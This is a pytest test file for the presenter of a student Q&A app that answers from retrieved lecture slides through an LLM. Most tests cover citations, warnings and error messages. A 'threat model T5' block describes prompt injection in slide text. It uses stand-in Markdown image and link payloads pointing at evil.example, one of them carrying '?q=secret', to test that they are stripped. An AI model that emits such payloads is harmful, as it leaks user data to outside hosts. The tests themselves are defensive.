"""Presenter for the student app: GeneratedAnswer -> display parts (no Streamlit needed)."""

from __future__ import annotations

import pytest

from ai_answerme.domain.answer import EvidenceItem, GeneratedAnswer
from ai_answerme.generation.llm import GenerationError
from ai_answerme.ui.presenter import (
    as_markdown,
    badge_citations,
    describe_error,
    friendly_location,
    present,
    short_label,
)


def evidence(label: str, location: str, text: str = "Slide text.") -> EvidenceItem:
    return EvidenceItem(
        label=label,
        chunk_id=f"c-{label}",
        subject_id="operating_systems",
        source_id="os_notes_02",
        pages=[3],
        location=location,
        heading_path=["Processes", "PCB"],
        text=text,
        retrieval_rank=int(label[1:]),
        retrieval_score=0.5,
    )


def answer(**overrides) -> GeneratedAnswer:
    fields = dict(
        question="What is a PCB?",
        subject_id="operating_systems",
        text="A PCB stores process state [S2].",
        insufficient_evidence=False,
        cited_labels=["S2"],
        invalid_labels=[],
        evidence=[evidence("S1", "os_notes_02 slide 3"), evidence("S2", "os_notes_02 slide 9")],
        model={"name": "qwen3:8b"},
        prompt_version="answer-0.3",
        config_version="gen-0.6",
        timing={"retrieval_ms": 120.0, "total_seconds": 12.345, "done_reason": "stop"},
    )
    fields.update(overrides)
    return GeneratedAnswer(**fields)


def test_cited_and_uncited_sources_are_split_in_citation_order():
    view = present(answer(cited_labels=["S2", "S1"], text="x [S2] y [S1]"))
    assert [s.label for s in view.cited] == ["S2", "S1"]
    assert view.uncited == []
    view = present(answer())
    assert [s.label for s in view.cited] == ["S2"]
    assert [s.label for s in view.uncited] == ["S1"]
    assert view.cited[0].location == "os_notes_02 slide 9"
    assert view.cited[0].heading == "Processes > PCB"


def test_answer_text_keeps_citation_labels():
    assert present(answer()).text == "A PCB stores process state [S2]."


def test_long_source_text_gets_a_short_excerpt_but_keeps_full_text():
    long_text = " ".join(f"w{i}" for i in range(200))
    source = present(answer(evidence=[evidence("S2", "loc", long_text)])).cited[0]
    assert source.text == long_text
    assert len(source.excerpt) < len(long_text)
    assert source.excerpt.endswith("…")
    short = present(answer()).cited[0]
    assert short.excerpt == "Slide text."


def test_insufficient_evidence_is_flagged_without_a_no_citation_warning():
    view = present(
        answer(
            text="INSUFFICIENT EVIDENCE: not in notes.", insufficient_evidence=True, cited_labels=[]
        )
    )
    assert view.insufficient
    assert view.warnings == []


def test_answer_without_citations_is_warned():
    view = present(answer(cited_labels=[], text="A PCB stores state."))
    assert any("does not cite" in w for w in view.warnings)


def test_invalid_labels_are_warned():
    view = present(answer(invalid_labels=["S9"], text="x [S2] [S9]"))
    assert any("S9" in w for w in view.warnings)


def test_cut_off_answer_is_warned():
    view = present(answer(timing={"total_seconds": 3.0, "done_reason": "length"}))
    assert any("cut off" in w for w in view.warnings)


def test_route_and_seconds():
    view = present(answer(route="worked"))
    assert view.route == "worked"
    assert view.seconds == 12.3
    assert present(answer(timing={})).seconds is None


def test_describe_error_hides_details_for_ollama_failures():
    message = describe_error(GenerationError("Ollama request to http://x failed: refused"))
    assert "Ollama" in message and "http://x" not in message
    assert "went wrong" in describe_error(ValueError("boom"))


def test_describe_error_treats_embedding_failures_as_ollama_down():
    from ai_answerme.retrieval.embeddings import EmbeddingError

    message = describe_error(EmbeddingError("Ollama request to http://x/api/tags failed"))
    assert "Ollama" in message and "http://x" not in message


# Threat model T5: text in a slide could steer the model into writing a Markdown image, which
# the browser would fetch from an outside address on display. Images and inline links in the
# answer are shown as plain text instead.
@pytest.mark.parametrize(
    ("raw", "shown"),
    [
        (
            "See ![diagram](http://evil.example/x.png?q=secret) [S1]",
            "See [image removed: diagram] [S1]",
        ),
        ("Read [the RFC](https://evil.example/a) [S1]", "Read the RFC [S1]"),
        ("![](https://evil.example/p.png)", "[image removed]"),
        ("Ref ![a][img]\n\n[img]: https://evil.example/p.png", "Ref [image removed: a]\n\n"),
        ("Plain [S1] and a list [S2][S3]", "Plain [S1] and a list [S2][S3]"),
    ],
)
def test_answer_images_and_links_are_shown_as_text(raw, shown):
    view = present(answer(text=raw))
    assert view.text == shown


def test_removed_image_or_link_is_warned():
    view = present(answer(text="See ![d](http://evil.example/x.png) [S2]"))
    assert any("image or link" in w for w in view.warnings)
    assert not any("image or link" in w for w in present(answer()).warnings)


@pytest.mark.parametrize(
    ("raw", "shown"),
    [
        ("A [S1][S12].", "A :blue-badge[S1]:blue-badge[S12]."),
        ("Code `x[S1]` and [S2]", "Code `x[S1]` and :blue-badge[S2]"),
        ("```\nfork() [S1]\n```\n[S2]", "```\nfork() [S1]\n```\n:blue-badge[S2]"),
        ("Array a[0] and [Sx]", "Array a[0] and [Sx]"),
    ],
)
def test_citations_become_badges_outside_code(raw, shown):
    assert badge_citations(raw) == shown


def test_friendly_location():
    assert friendly_location("os_notes_02 slide 9") == "Operating Systems notes 02, slide 9"
    assert (
        friendly_location("tcpip_internetworking:tcpip_notes_05 page 12")
        == "TCP/IP notes 05, page 12"
    )
    assert friendly_location("other_file slide 1") == "other_file slide 1"


def test_short_label_is_one_line_cut_at_a_word():
    assert short_label("What is\na PCB?") == "What is a PCB?"
    assert short_label("one two three", limit=9) == "one two …"


def test_markdown_export_lists_the_cited_slides_only():
    view = present(answer())
    text = as_markdown("What is a PCB?", view)
    assert "What is a PCB?" in text and view.text in text
    assert text.count("- [S") == len(view.cited)
